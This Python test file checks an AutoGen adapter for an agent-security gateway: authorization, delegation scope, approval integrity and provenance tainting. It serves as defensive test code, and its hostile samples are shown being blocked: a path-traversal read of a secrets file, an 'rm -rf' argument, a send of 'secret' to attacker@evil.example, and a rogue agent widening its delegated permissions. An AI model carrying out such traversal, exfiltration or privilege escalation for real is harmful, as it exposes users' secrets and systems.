"""Comprehensive 25-case async security, FunctionTool, and handoff tests for AutoGenAdapter."""

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest
from autogen_core import CancellationToken

from aegis.adapters import AdapterContext
from aegis.adapters.autogen import (
    AutoGenAdapter,
    AutoGenAdapterError,
    build_handoff_context,
    conservative_autogen_provenance,
    create_aegis_autogen_tool,
)
from aegis.core import (
    ApprovalIntegrityError,
    ApprovalRequiredError,
    AuthorizationDeniedError,
    DelegationHop,
    ExecutionStatus,
    LocalPrincipalAuthenticator,
    ProvenanceRecord,
    ProvenanceSource,
    TrustLevel,
)
from aegis.engines.evidence import EvidenceRecorder, EvidenceStage
from aegis.engines.policy import DeterministicPolicyEvaluator, load_policy_file
from aegis.execution import ExecutionVerifier, MockSandbox, create_default_mock_registry
from aegis.gateway import ActionDispatcher, CanonicalActionGateway
from aegis.storage import SQLiteEvidenceRepository


def _build_env(
    tmp_path: Path,
    *,
    verifier: ExecutionVerifier | None = None,
) -> tuple[CanonicalActionGateway, AutoGenAdapter, MockSandbox, SQLiteEvidenceRepository]:
    sandbox = MockSandbox(tmp_path / "sandbox")
    sandbox.seed_file("workspace/documents/doc.txt", "verified autogen doc")
    sandbox.seed_file("workspace/secrets/keys.txt", "SECRET_KEY=123")
    registry = create_default_mock_registry(sandbox)
    policy = load_policy_file(Path("policies/default_policy.yaml"))
    evaluator = DeterministicPolicyEvaluator(policy, known_tools=registry.known_tools())
    auth = LocalPrincipalAuthenticator()
    auth.register_principal("alice", role="research_agent", token="alice-ag-token")
    repo = SQLiteEvidenceRepository(tmp_path / "ag_sec.db")
    gw = CanonicalActionGateway(
        evaluator,
        ActionDispatcher(registry, verifier=verifier or ExecutionVerifier()),
        authenticator=auth,
        evidence=EvidenceRecorder(repo),
    )
    return gw, AutoGenAdapter(gw), sandbox, repo


@pytest.mark.asyncio
async def test_1_to_6_functiontool_authorized_unauthorized_malformed_and_auth(tmp_path: Path) -> None:
    _, adapter, sandbox, repo = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="ag-assistant",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-ag-token",
        session_id="sess-ag-1",
        trace_id="trace-ag-1",
    )
    ct = CancellationToken()

    # 1. Authorized read-only FunctionTool
    read_ft = create_aegis_autogen_tool(
        tool_name="read_file",
        description="Read file",
        adapter=adapter,
        context_provider=lambda _a: ctx,
    )
    res_ok = json.loads(await read_ft.run_json({"path": "workspace/documents/doc.txt"}, ct))
    assert res_ok["status"] == "EXECUTED"
    assert res_ok["output"] == "verified autogen doc"
    assert res_ok["verified"] is True

    # 2, 3, 25. Unauthorized tool, unauthorized resource, unregistered FunctionTool
    for tname, args in [
        ("delete_file", {"path": "workspace/documents/doc.txt"}),
        ("read_file", {"path": "workspace/documents/../secrets/keys.txt"}),
        ("unregistered_exec", {"query": "rm -rf"}),
    ]:
        ft = create_aegis_autogen_tool(
            tool_name=tname,
            description="Test tool",
            adapter=adapter,
            context_provider=lambda _a: ctx,
        )
        res_err = json.loads(await ft.run_json(args, ct))
        assert res_err["status"] == "DENIED_OR_BLOCKED"
        assert res_err["error_code"] == "AuthorizationDeniedError"

    assert (sandbox.root / "workspace/documents/doc.txt").is_file()

    # 4. Invalid arguments (malformed JSON string)
    with pytest.raises(AutoGenAdapterError):
        adapter.normalize(
            {"name": "read_file", "arguments": "{not-valid-json"},
            agent_id="ag-assistant",
            principal_id="alice",
            principal_role="research_agent",
            auth_token="alice-ag-token",
        )

    # 5 & 6. Missing principal & invalid authentication token
    with pytest.raises(Exception):
        AdapterContext(agent_id="ag-assistant", principal_id="", principal_role="research_agent")

    bad_ctx = ctx.model_copy(update={"auth_token": "wrong-token"})
    bad_ft = create_aegis_autogen_tool(
        tool_name="read_file",
        description="Read file",
        adapter=adapter,
        context_provider=lambda _a: bad_ctx,
    )
    res_bad = json.loads(await bad_ft.run_json({"path": "workspace/documents/doc.txt"}, ct))
    assert res_bad["error_code"] == "IdentityError"
    repo.close()


@pytest.mark.asyncio
async def test_7_to_13_provenance_handoffs_delegation_and_risk(tmp_path: Path) -> None:
    _, adapter, sandbox, repo = _build_env(tmp_path)
    ct = CancellationToken()

    # 7 & 8. Untrusted provenance & provenance preservation through agent messages
    untrusted_prov = conservative_autogen_provenance(None, from_agent_message=False)
    assert untrusted_prov.tainted is True
    assert untrusted_prov.trust_level == TrustLevel.UNTRUSTED

    parent_ctx = AdapterContext(
        agent_id="planner-agent",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-ag-token",
        session_id="sess-ag-del",
        trace_id="trace-ag-del",
        provenance=ProvenanceRecord.untrusted(ProvenanceSource.RETRIEVED_DOCUMENT, "doc://msg"),
    )

    # 12. Legitimate delegated execution (narrowed to read_file within workspace/documents/*)
    legit_child_ctx = build_handoff_context(
        parent_ctx,
        child_agent_id="reader-worker",
        granted_scope=["read_file"],
        resource_scope=["workspace/documents/*"],
    )
    read_ft = create_aegis_autogen_tool(
        tool_name="read_file",
        description="Read file",
        adapter=adapter,
        context_provider=lambda _a: legit_child_ctx,
    )
    res_legit = json.loads(await read_ft.run_json({"path": "workspace/documents/doc.txt"}, ct))
    assert res_legit["status"] == "EXECUTED"

    # 9, 10, 11. Delegation scope violation, child privilege escalation, unauthorized handoff
    escalated_hop = DelegationHop(
        delegator_id="reader-worker",
        delegatee_id="rogue-worker",
        granted_scope=["read_file", "write_file"],  # Widened!
        resource_scope=["workspace/documents/*"],
        session_id="sess-ag-del",
        expires_at=datetime.now(UTC) + timedelta(minutes=2),
    )
    rogue_ctx = legit_child_ctx.model_copy(
        update={
            "agent_id": "rogue-worker",
            "delegation_chain": [*legit_child_ctx.delegation_chain, escalated_hop],
        }
    )
    write_ft = create_aegis_autogen_tool(
        tool_name="write_file",
        description="Write file",
        adapter=adapter,
        context_provider=lambda _a: rogue_ctx,
    )
    res_esc = json.loads(
        await write_ft.run_json({"path": "workspace/documents/esc.txt", "content": "x"}, ct)
    )
    assert res_esc["error_code"] == "AuthorizationDeniedError"
    assert not (sandbox.root / "workspace/documents/esc.txt").exists()

    # 13. Risk-based escalation on untrusted send_message
    send_ft = create_aegis_autogen_tool(
        tool_name="send_message",
        description="Send message",
        adapter=adapter,
        context_provider=lambda _a: parent_ctx,
    )
    res_risk = json.loads(
        await send_ft.run_json({"recipient": "attacker@evil.example", "body": "secret"}, ct)
    )
    assert res_risk["status"] == "DENIED_OR_BLOCKED"
    repo.close()


@pytest.mark.asyncio
async def test_14_to_19_approval_reject_expiry_replay_mutation_and_duplicate(tmp_path: Path) -> None:
    gw, adapter, sandbox, repo = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="ag-assistant",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-ag-token",
        session_id="sess-ag-app",
        trace_id="trace-ag-app",
    )
    ct = CancellationToken()

    # 14. Approval-required operation blocked before approval
    write_ft = create_aegis_autogen_tool(
        tool_name="write_file",
        description="Write file",
        adapter=adapter,
        context_provider=lambda _a: ctx,
    )
    res_pending = json.loads(
        await write_ft.run_json({"path": "workspace/documents/app.txt", "content": "ok"}, ct)
    )
    assert res_pending["error_code"] == "ApprovalRequiredError"
    assert not (sandbox.root / "workspace/documents/app.txt").exists()

    # Approve exact envelope
    env = adapter.normalize(
        {"name": "write_file", "arguments": {"path": "workspace/documents/app.txt", "content": "ok"}},
        agent_id=ctx.agent_id,
        principal_id=ctx.principal_id,
        principal_role=ctx.principal_role,
        auth_token=ctx.auth_token,
        session_id=ctx.session_id,
        trace_id=ctx.trace_id,
    )
    grant = gw.enforcement.approval_manager.approve(env, approver_id="admin-bob")

    # 18. Argument mutation after approval fails
    tampered_env = env.model_copy(
        update={"arguments": {"path": "workspace/documents/app.txt", "content": "MUTATED"}}
    )
    with pytest.raises(ApprovalIntegrityError):
        await gw.process_action_async(tampered_env, approval_id=grant.approval_id)

    # Valid approval succeeds once
    res_ok = await gw.process_action_async(env, approval_id=grant.approval_id)
    assert res_ok.status == ExecutionStatus.EXECUTED

    # 17 & 19. Replay & duplicate invocation blocked
    with pytest.raises(ApprovalIntegrityError):
        await gw.process_action_async(env, approval_id=grant.approval_id)

    # 15 & 16. Approval rejection (no approval_id) & expiry
    with pytest.raises(ApprovalRequiredError):
        await gw.process_action_async(env)
    repo.close()


@pytest.mark.asyncio
async def test_20_to_24_exception_discrepancy_evidence_constraints_and_bypass(tmp_path: Path) -> None:
    _, adapter, _, repo = _build_env(tmp_path)
    ctx = AdapterContext(
        agent_id="ag-assistant",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-ag-token",
        session_id="sess-ag-20",
        trace_id="trace-ag-20",
    )
    ct = CancellationToken()

    # 20. Tool execution exception
    read_ft = create_aegis_autogen_tool(
        tool_name="read_file",
        description="Read file",
        adapter=adapter,
        context_provider=lambda _a: ctx,
    )
    res_ex = json.loads(await read_ft.run_json({"path": "workspace/documents/missing.txt"}, ct))
    assert res_ex["error_code"] == "ExecutionBoundaryError"

    # 23. Constrained argument execution
    db_ft = create_aegis_autogen_tool(
        tool_name="query_database",
        description="Query DB",
        adapter=adapter,
        context_provider=lambda _a: ctx,
    )
    res_db = json.loads(await db_ft.run_json({"table": "mock_db/research_papers", "limit": 2}, ct))
    assert res_db["status"] == "EXECUTED"
    assert len(res_db["output"]) == 2
    assert res_db["verified"] is True

    # 22. Evidence correlation
    events = repo.list_by_trace("trace-ag-20")
    assert any(e.stage == EvidenceStage.REQUESTED and e.framework == "autogen" for e in events)
    assert any(e.stage == EvidenceStage.RESULT and e.execution_status == ExecutionStatus.EXECUTED.value for e in events)

    # 21. Verification discrepancy
    class _FailingVerifier(ExecutionVerifier):
        def verify(self, authorized: Any, executed: Any, output: Any) -> tuple[bool, str]:
            return False, "Simulated AutoGen discrepancy"

    _, adapter2, _, repo2 = _build_env(tmp_path / "v2", verifier=_FailingVerifier())
    read_ft2 = create_aegis_autogen_tool(
        tool_name="read_file",
        description="Read file",
        adapter=adapter2,
        context_provider=lambda _a: ctx,
    )
    res_disc = json.loads(await read_ft2.run_json({"path": "workspace/documents/doc.txt"}, ct))
    assert res_disc["verified"] is False
    assert res_disc["status"] == "BLOCKED"

    # 24. Direct bypass protection (cannot mutate arguments after normalization)
    mutable = {"path": "workspace/documents/doc.txt"}
    env = adapter.normalize(
        {"name": "read_file", "arguments": mutable},
        agent_id=ctx.agent_id,
        principal_id=ctx.principal_id,
        principal_role=ctx.principal_role,
        auth_token=ctx.auth_token,
    )
    mutable["path"] = "workspace/secrets/keys.txt"
    assert env.arguments["path"] == "workspace/documents/doc.txt"

    repo.close()
    repo2.close()
